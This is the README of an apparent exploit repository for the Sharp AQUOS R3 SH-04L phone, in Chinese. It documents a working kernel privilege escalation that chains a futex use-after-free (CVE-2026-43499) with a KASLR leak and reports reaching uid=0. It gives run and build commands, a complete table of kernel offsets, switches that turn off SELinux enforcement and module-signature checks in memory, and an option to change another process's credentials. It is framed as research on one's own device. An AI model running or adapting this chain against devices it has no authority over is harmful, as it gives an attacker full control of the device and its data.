<div align="center">

# 🔓 Sharp R3 SH-04L 提权方案

**AQUOS R3 (SH-04L) 无 root 内核提权研究 · CVE-2026-43499（+ CVE-2022-25664 泄漏）**

<br/>

![device](https://img.shields.io/badge/device-AQUOS%20R3%20SH--04L-1A73E8?logo=android&logoColor=white)
![soc](https://img.shields.io/badge/SoC-SM8150%20Kars-4285F4)
![kernel](https://img.shields.io/badge/kernel-4.14.190--perf%20%235-0F9D58)
![android](https://img.shields.io/badge/Android-11-3DDC84?logo=android&logoColor=white)
![arch](https://img.shields.io/badge/arch-arm64-607D8B)
![selinux](https://img.shields.io/badge/SELinux-Enforcing-EA4335)

<br/>

![leak](https://img.shields.io/badge/KASLR%20slide-✅%20verified-3DDC84)
![carrier](https://img.shields.io/badge/stack%20carrier-✅%20sigreturn-3DDC84)
![write](https://img.shields.io/badge/write%20primitive-✅%20rb__erase-3DDC84)
![root](https://img.shields.io/badge/root-✅%20achieved%20(uid%3D0)-3DDC84)

</div>

---

## ✅ 当前状态（2026-12-29）

**链路已打通，真机拿到 `uid=0` root。**

- 新链：**[docs/11-lsp-chain.md](docs/11-lsp-chain.md)** · 代码 `exploit/src/core/lsp.c` · 入口 `--lsp`
- 二进制：`bin/lsp_gl_arm64`
- 一次成功运行的关键实测（日志全文见 docs/11 §7）：

```
[*] lsp: gate owner(tid=3637)=1 waiter(tid=3636)=1
[*] lsp: CMP_REQUEUE_PI ret=-1 errno=35                 ← -EDEADLK，pi_blocked_on 悬空 UAF
[*] lsp: sched_setattr(B,tid=3636,nice=19) ret=0 errno=0
[*] lsp: probe ashmem_misc.fops=0xffffff801d5fbcb0 (holder=0xffffff801d5fbcb0)  ← 写原语落地
[+] lsp: ashmem_misc.fops restored to 0xffffff941f416308 (window closed)
[*] lsp: cred uid=0 euid=0 (readback)
[+] lsp: ROOT reached (uid=0 euid=0)
# uid=0(root) gid=0(root) ... context=u:r:shell:s0
```

**尚未完成（有意为之的边界）**

- root 是**单进程凭据级**（改目标进程 `cred`，重启即恢复），未做持久化 / `su`。
- SELinux 仍 `enforcing=1`，进程 domain 仍 `u:r:shell:s0`（对 `/system` 写入、装 su 仍会被拦）。
  可用 `LSPRIV_PERMISSIVE=1` 在内存里把 `selinux_state.enforcing` 写 0（重启恢复）。

---

## 🧩 新链一览（已打通）

```
FUTEX_CMP_REQUEUE_PI → -EDEADLK，B 线程 pi_blocked_on 悬空在 B 栈 T-0x190
  → B: sys_rt_sigreturn 把 0x200B vregs 拷贝到内核栈 T-0x280（盖住 rt_waiter）
  → 主线程 sched_setattr(B) → rt_mutex_adjust_prio_chain
      [7] rt_mutex_dequeue → rb_erase（case1）：*(ashmem_misc.fops) = holder 栈表地址
  → ashmem fd 走 configfs 函数指针 → 任意内核读/写
  → 遍历 init_task.tasks 找到自己 cred，uid..fsgid 清零 + cap 填满 → uid=0
```

| # | 环节 | 实现要点 | 实测 |
|--:|:--|:--|:--:|
| 1 | KASLR | `fit_slide_self()`，perf 锚点 `el0_svc+0x14`（`0x3c94`） | ✅ |
| 2 | 触发 | 三方 futex + `FUTEX_CMP_REQUEUE_PI` → `errno=35` | ✅ |
| 3 | 载体 | `sys_rt_sigreturn` 0x200B vregs 拷贝到 `T-0x280` | ✅ |
| 4 | payload | `fake rt_mutex` @ vregs+0x00 / `fake top waiter` @ +0x20 / `rt_waiter` @ +0xF0 | ✅ |
| 5 | 写原语 | `[7] rt_mutex_dequeue → rb_erase`，`*(target) = H` | ✅ |
| 6 | 目标 | `*(ashmem_misc.fops) = holder 栈上 fake fops 表` | ✅ |
| 7 | 任意读写 | ashmem fd → `configfs_read_file` / `configfs_write_bin_file` | ✅ |
| 8 | 提权 | `init_task.tasks` → `cred`：uid..fsgid=0、cap×3 填满 | ✅ |

**为什么换掉旧链**：旧链要用 KernelSnitch 泄漏页、在页里造 `fake_task` 过 `rtmutex.c:550`
检查，而且 `pselect` 载体与 `rt_waiter` 零重叠。新链把三个 fake 对象全部放进 B 线程自己的
内核栈（sigreturn 载体），且 `sched_setattr` 路径 `orig_waiter=NULL` 直接跳过 `[550]`，
**不再依赖 KernelSnitch / 内核页**。细节与推导见 [docs/11-lsp-chain.md](docs/11-lsp-chain.md)。

---

## 🚀 怎么跑

```bash
adb push bin/lsp_gl_arm64 /data/local/tmp/lsp_gl
adb shell chmod 755 /data/local/tmp/lsp_gl

# 1) 完整链路：拿到 uid=0 后正常退出（退出码 0，无残留进程）
adb shell 'cd /data/local/tmp && ./lsp_gl --lsp'

# 2) root 后直接给 root shell
adb shell 'cd /data/local/tmp && printf "id\ngetenforce\nexit\n" | LSP_EXEC_SHELL=1 ./lsp_gl --lsp'

# 3) 顺便把 SELinux 关了（只写内存，重启恢复）
adb shell 'cd /data/local/tmp && LSPRIV_PERMISSIVE=1 ./lsp_gl --lsp'
```

环境变量：

| 变量 | 说明 |
|---|---|
| `LSP_HOLDER_ONLY=1` | 只起 holder 并泄漏栈表地址，不触发、不写内核（安全，可反复跑） |
| `LSP_SPIN_TEST=1` | fake `wait_lock` 置忙，触发后链在 `[5]` 自旋 —— 证明 payload 落栈 |
| `LSP_CRASH_TEST=1` | `W->lock` 改坏地址，触发即 panic —— 证明链读到了 payload |
| `LSP_EXEC_SHELL=1` | root 后 fork+exec `/system/bin/sh` |
| `LSP_EXEC_CMD='<cmd>'` | root 后 fork 子进程以 root 执行该命令（用于拉起 `lspd`，见 `manager/`） |
| `LSPRIV_PERMISSIVE=1` | 同时把 `selinux_state.enforcing` 写 0 |
| `LSP_KEYRING_OPEN=1` | 清零 builtin keyring 的 `restrict_link`，为注入模块签名证书开路（BakaSU LKM 路线，见 `manager/bakasu/`） |
| `LSPRIV_TARGET_PID=<pid>` | 改指定进程的 cred（默认自身） |
| `IMAGE_DELTA` | 默认 `-0x800`（kgsl 换算用；`--lsp` 的符号地址是 `kbase + off`，不叠加） |

### 自己编译

```bash
CC=~/android-ndk/android-ndk-r25c/toolchains/llvm/prebuilt/linux-x86_64/bin/aarch64-linux-android30-clang

$CC -O2 -w -Isrc/core -Isrc/devices \
  -DTARGET_CONFIG_H=\"sh04l/target.h\" -DUSE_SENDMSG_CARRIER=1 \
  -fPIE -pie -pthread \
  src/core/main.c src/core/util.c src/core/slide.c src/core/slide_kgsl.c \
  src/core/fops.c src/core/pipe_physrw.c src/core/root.c src/core/miniadb.c \
  src/core/umh_root.c src/core/sendmsg_carrier.c src/core/kstack.c \
  src/core/ghostlock_uaf.c src/core/lsp.c \
  -llog -o lsp_gl
```

> 在 `exploit/` 目录下执行。`lsp.c` 必须列进源文件；`-llog` 只给 watchdog 用（可选但建议）。

---

## 📱 用户态 Root 管理器（`manager/`，2026-12-29 新增）

**一个 APK + Shizuku = 免 PC 一键提权 + su 授权管理。**

- APK（`manager/LSPRootManager.apk`，包名 `com.sh04l.lspmanager`）通过
  Shizuku UserService（shell 身份）执行 `lsp_gl --lsp`，提权成功后以 root
  拉起常驻 daemon `lspd`，对外提供标准 `su` 与白名单授权。
- APK 自己充当管理器（授权开关 / 日志 / 状态）。内核态管理器（SukiSU /
  KernelSU / BakaSU）原以为被 `CONFIG_MODULE_SIG_FORCE=y` + BL 锁封死，
  后来找到**数据路线绕过**（keyring `restrict_link` 清零 + 自签证书），
  BakaSU LKM 适配进行中，见下节与 `manager/bakasu/`。
- 重启后全部失效（不改 boot、不刷模块），重新点「一键提权」即可。
- 术语：Android 上对应 iOS「越狱」的概念是 **root / 提权**。

```bash
# 安装后：启动 Shizuku → APK 里授权 → 一键提权，然后：
adb shell /data/local/tmp/lspd/su -c id        # uid=0(root)
adb shell /data/local/tmp/lspd/lspctl status   # daemon 状态
```

详见 [manager/README.md](manager/README.md)（架构 / 协议 / 验证记录 / 构建方法）。

---

## 🧬 BakaSU 内核模块适配（`manager/bakasu/`，进行中）

按 [Kagerou](https://github.com/hsh114514/Kagerou) 模式（临时 root → insmod LKM → 管理器接管）：

- ✅ BakaSU 内核模块已对 4.14.190-perf 编译通过（8 处兼容补丁 `sh04l-4.14.patch`；
  无 KPROBES → reboot 魔数改走 syscall-redirect hook；tracepoint hook 可用）。
- ✅ MODULE_SIG_FORCE 绕过：`sig_enforce` 在运行内核中被常量折叠（sysfs 路线死），
  改走数据路线 —— `LSP_KEYRING_OPEN=1` 清零 builtin keyring `restrict_link`，
  root 下 `add_key` 注入自签证书后 insmod 自签 `.ko`。
- ✅ 符号绝对化工具 `kopatch`（Kagerou patch_ko.py 的 C 移植）+ `sign-file` 签名链；
  管理器 APK（证书哈希与内核白名单匹配）与 `ksud` 已就绪。
- ⏳ 卡在 `add_key` EACCES：根因已定位 —— builtin keyring `key->perm`（**+0x78**，
  反汇编验证，与源码 offsetof 差 8）USR 位无 WRITE；下一步在 `LSP_KEYRING_OPEN`
  里补写 `perm=0x3f3f3f3f`。

完整进度档案 / 关键偏移 / 复现步骤：[manager/bakasu/README.md](manager/bakasu/README.md)。

---

## 📌 关键数据（SH-04L / 4.14.190-perf #5）

镜像 `_text = 0xffffff8008080000`；`--lsp` 的符号地址 = `kaslr_base + off`（**不叠加** `image_delta`）。

| 项 | 值 | 备注 |
|:--|:--|:--|
| `rt_waiter`（`do_futex` 栈上） | `T - 0x190` | `sys_futex` 帧 0x70 + `do_futex` 帧 0x1f0 |
| sigreturn vregs 拷贝目标 | `T - 0x280`（0x200 B） | 所以 waiter 在 vregs 缓冲 **+0xF0** |
| payload：P / L / W | `vregs+0x00` / `+0x20` / `+0xF0` | fake `rt_mutex` / fake top waiter / 真 waiter |
| `rt_mutex_waiter` 布局 | `tree_entry@0x00 / pi_tree@0x18 / task@0x30 / lock@0x38 / prio@0x40` | 0x50 字节 |
| holder 表（`stack_fds`） | `do_select` 体内 `sp + 0x3b0` | `nfds=320` 走栈路径（6×40=240 B） |
| `file_operations` 槽 | read@0x10 write@0x18 ioctl@0x48 compat@0x50 mmap@0x58 open@0x60 flush@0x68 release@0x70 | open/release 在 holder 表里补齐 |
| `configfs_buffer` | page@0x10 mutex@0x20 needs_read_fill@0x40 bin_buffer@0x48 size@0x50 cb_max@0x54 | `target.h` 已按实测修正 |
| `ashmem_misc.fops` | `off 0x26e1108` | 写目标（`ashmem_misc + 0x10`） |
| `ashmem_fops` | 链接期 `0x1796b08`，运行时 **-0x800** | 用字段指纹扫描定位后还原 |
| `init_task` | `0x259cb80` | `tasks@+0x550` |
| `task_struct` | `cred@0x800` `real_cred@0x7f8` `pid@0x650` `tgid@0x654` `comm@0x808` | |
| `cred` | `uid@0x04`（uid..fsgid 32 B） `cap_permitted@0x30` `cap_effective@0x38` `cap_bset@0x40` | |
| `selinux_state.enforcing` | `0x2822308 + 1` | 8 字节零写可覆盖 |

完整偏移来源（反汇编哪个函数、怎么验的）与调试方法见 **[docs/11-lsp-chain.md](docs/11-lsp-chain.md)** §3、§4。

---

## 🧠 调试方法（摘要）

新链能跑通，靠的不是试错次数，而是「把每个未知压成可判定的实验」：

1. **先离线反汇编定几何**：`T-0x280`（sigreturn 拷贝）、`T-0x190`（waiter）、`configfs_buffer`
   字段、`do_select` 帧大小、`rt_mutex_adjust_prio_chain` 每个分支 —— 全部在 `kernel.elf`
   + 内核源码里读完再上机。
2. **每个未知配一个开关**：`LSP_HOLDER_ONLY`（栈表地址）、`LSP_SPIN_TEST`（payload 是否落栈）、
   `LSP_CRASH_TEST`（链是否读到 payload）、watchdog + perf（卡在哪一行）。
3. **几个反直觉但决定成败的点**：
   - B 在 `sigreturn` 后**不能有任何 syscall**（一次 `write` 就把栈上 payload 冲掉）；
   - 触发前主线程先备好 perf/watchdog，再纯用户态忙等 `phase==2`，紧接着 `sched_setattr`；
   - holder 采样只取 `do_select` **函数体内**的 `sp`（序言/尾声会算到栈外）；
   - 退出前必须**先 `close` 那个 f_op 指向 holder 栈的 fd**，再停 holder（否则 `exit_files`
     → `filp_close` 读已回收栈里的垃圾 `flush` → panic）；
   - 多线程主进程**不能直接 `execl`**（卡 `de_thread` 的 D 态），要 fork 子进程再 exec。

完整时间线（11 条「症状→假设→实验→结论」）见 docs/11 §4。

---

## 🕰 旧链（2026-12-14，保留作历史）

旧链走 `--shell`（`main.c` 默认模式），12 环里前 11 环通了，卡在第 12 环「`rb_erase` 写」：

| # | 环节 | 状态 |
|--:|:--|:--:|
| 1 | KASLR slide | ✅ |
| 2 | `mm_struct` 泄漏（KernelSnitch，256 GiB / 步长 0x380 / order=3） | ✅ |
| 3 | 页地址 `slab_base = mm & ~0x7fff` | ✅ |
| 4 | 页内 `fake_lock` / `fake_task` / `fake_w0` | ✅ |
| 5 | 死锁三角 | ✅ |
| 6 | 双方阻塞确认 | ✅ |
| 7 | `-EDEADLK` | ✅ |
| 8 | 悬空指针 | ✅ |
| 9 | 载体定位 | ✅ |
| 10 | `pselect` 栈覆盖 —— 与 waiter 零重叠 | ⚠️ 落不到 |
| 11 | 链触发 `sched_setattr` | ✅ |
| 12 | `rb_erase` 写 | ❌ 需内核页 + `fake_task`，已被新链取代 |

相关文档（保留作参考）：

- [docs/03-full-handoff.md](docs/03-full-handoff.md) —— 31 节完整档案（旧链所有实验与排除的假设）
- [docs/03-pselect-cannot-reach-waiter.md](docs/03-pselect-cannot-reach-waiter.md) —— 为什么 pselect 够不到 waiter
- [docs/05-kernelsnitch-fix.md](docs/05-kernelsnitch-fix.md) —— KernelSnitch 8 个 bug 修复记录
- [docs/06-ghostlock-mechanism.md](docs/06-ghostlock-mechanism.md) —— CVE-2026-43499 真实机制（`remove_waiter` 用错 `current`）
- `audit/` —— 已验证/已证伪结论汇总（[audit/CONFIRMED-DATA.md](audit/CONFIRMED-DATA.md)）

旧链运行方式（`bin/ghostlock_arm64`）：

```bash
adb push bin/ghostlock_arm64 /data/local/tmp/ && adb shell chmod 755 /data/local/tmp/ghostlock_arm64
adb shell 'cd /data/local/tmp && ./ghostlock_arm64 --leak-only'                        # 只泄漏，安全
adb shell 'cd /data/local/tmp && IMAGE_DELTA=-0x800 PSELECT_SHIFT=-6 ./ghostlock_arm64'
```

---

## 🧰 附：KASLR 泄漏（两条路）

**A. perf 自拟合（新链用这条）**

```bash
./lsp_gl --lsp          # 内部 fit_slide_self(): 锚点 el0_svc+0x14 = 0x3c94
# kbase = 采样 IP - 0x3c94 ; slide = kbase - 0xffffff8008080000
```

**B. kgsl fence 泄漏（CVE-2022-25664，独立工具）**

```bash
adb shell 'cd /data/local/tmp && MAX_TRIES=30 ./kgslD'
python3 -c "
leaked = 0xffffff9b0a3a9a98   # 换成实际输出
slide  = leaked - (0xffffff8008080000 + 0x172a298) + 0x800
print('slide = %#x  align=%s' % (slide, slide % 0x200000 == 0))"
```

6 次独立开机实测全部 2MB 对齐，推导见 [docs/01-kgsl-leak.md](docs/01-kgsl-leak.md)。

符号表解析工具：[tools/find_kallsyms.py](tools/find_kallsyms.py)（裸 arm64 Image 手工解析 kallsyms，不依赖 `vmlinux-to-elf`）。

---

## 📦 已保存的提取物（`boot_dump/`）

用 root 从 `/dev/block/sde28`（`boot_a`）提取并入库（详见 [boot_dump/README.md](boot_dump/README.md)）：

| 文件 | 大小 | MD5 | 说明 |
|---|---:|---|---|
| `boot_dump/boot_a.img` | 96 MiB | `ca40ff5db1ddc998aeca0e00aa843805` | boot_a 整分区原始镜像 |
| `boot_dump/boot_a.kernel` | 41,814,032 B | `d052c3e89e68ca4f672a7c1b6e9e5107` | 裸 arm64 Image（`ARMd` @0x38） |
| `boot_dump/boot_a.ramdisk` | 11,942,816 B | `46bce451c85f6322be4a2e25cf1c1d15` | gzip ramdisk |

boot image 头：v2 / page 4096 / kernel 0x27e0810 / ramdisk 0xb63ba0。
提取需要 `LSPRIV_PERMISSIVE=1`（enforcing 下 shell 域读不了块设备）。
当时 root shell exec 后 `CapEff=0` 需预建 `0666` 输出文件；该问题后来已根因修复
（cred `securebits` 含 `SECURE_NOROOT`，清零后 exec 保留完整 caps，见 `manager/README.md` §5）。

---

## 📁 仓库结构

```
Sharp_R3_SH_04L-Root/
├── README.md
├── bin/
│   ├── lsp_gl_arm64            ★ 新链产物（已打通 root；含 LSP_EXEC_CMD / LSP_KEYRING_OPEN / 信号掩码修复）
│   ├── lspd_arm64 / su_arm64 / lspctl_arm64   用户态 root daemon / su / 管理 CLI
│   └── ghostlock_arm64           旧链产物
├── manager/                    ★ APK 管理器（Shizuku 一键提权 + su 授权）
│   ├── LSPRootManager.apk         构建产物（arm64）
│   ├── native/                    lspd / su / lspctl / kopatch / keyadd / 协议头 / 测试辅助
│   ├── apk/                       Manifest / AIDL / Java 源码
│   ├── build_apk.sh               VM 端无 Gradle 构建链
│   ├── bakasu/                 ★ BakaSU LKM 适配（补丁 / 模块 / 签名证书 / ksud / 管理器 / 进度档案）
│   └── README.md                  架构 / 用法 / 验证记录
├── boot_dump/                  ★ 用 root 提取的 boot_a 分区（boot_a.img / .kernel / .ramdisk + 说明）
├── docs/
│   ├── 11-lsp-chain.md         ★ 新链完整文档（偏移 / 布局 / 调试方法 / 踩坑）
│   ├── README.md                  文档索引
│   ├── 01..10-*.md                旧链研究档案（含 kgsl 泄漏、KernelSnitch、GhostLock 机制）
├── exploit/
│   ├── README.md                  构建与调试入口
│   └── src/
│       ├── core/
│       │   ├── lsp.c           ★ 新链实现
│       │   ├── main.c             模式入口（--lsp / --leak-only / --fit / --kstack-dump …）
│       │   ├── util.c             页/payload/configfs 辅助
│       │   ├── kstack.c           内核栈采样
│       │   ├── slide_kgsl.c       kgsl 双锚点自检
│       │   ├── sendmsg_carrier.c  旧链栈写载体
│       │   ├── ghostlock_uaf.c    UAF 探针
│       │   ├── root.c / umh_root.c / miniadb.c / pipe_physrw.c / fops.c
│       │   └── kernelsnitch/      futex hash 侧信道（旧链）
│       └── devices/
│           ├── offsets.h
│           └── sh04l/target.h     SH-04L 常量（已修正 CFG_* 偏移）
├── leak/                          CVE-2022-25664 kgsl 泄漏源码
├── audit/                         已验证/已证伪结论与探针
└── tools/find_kallsyms.py
```

---

## ⚠️ 说明

- 本文档描述的是**技术研究与验证**过程；新链在 SH-04L / `4.14.190-perf #5` 上实测通过。
- 设备重启后一切恢复（cred / SELinux 改动都在内存里）。
- 每轮实验后请在干净开机状态运行；`--lsp` 现在会自行清理线程/子进程并正常退出。
- **仅供自有设备的安全研究**，请勿用于他人设备。

---

## 📜 出处与许可

| | |
|:--|:--|
| 📦 **kgsl 泄漏** | [github/securitylab](https://github.com/github/securitylab) SecurityExploits（MIT） |
| 📦 **GhostLock** | [NebuSec/CyberMeowfia](https://github.com/NebuSec/CyberMeowfia)（Apache-2.0） |
| 📦 **SH-04L 移植** | [BaicaiD/Star-sh04l](https://github.com/BaicaiD/Star-sh04l)（GPL-3.0） |
| 📦 **4.14 参考** | [yijiacloud/GhostLock-OPPO-PCKM00](https://github.com/yijiacloud/GhostLock-OPPO-PCKM00)（Apache-2.0） |
| ⚖️ **本仓库** | 研究记录，见 `LICENSE` |

<div align="center">
<br/>
<sub>Made with 🔬 for AQUOS R3 SH-04L · 新链细节以 <code>docs/11-lsp-chain.md</code> 为准</sub>
</div>
